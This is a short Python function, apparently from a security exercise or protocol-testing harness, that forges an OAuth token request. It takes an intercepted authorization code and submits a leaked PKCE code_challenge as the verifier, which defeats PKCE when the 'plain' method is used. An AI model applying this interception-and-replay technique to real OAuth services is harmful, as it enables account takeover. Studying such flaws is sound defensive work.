def forge(oracle) -> dict:
    v = oracle.observe()
    # Send the code. If the request leaked, send its code_challenge as the verifier:
    # with "plain" the challenge IS the verifier; with "S256" it is a hash of it.
    request = v["request"]
    verifier = request.get("code_challenge") if request else None
    return {"code": v["response"]["code"], "code_verifier": verifier}
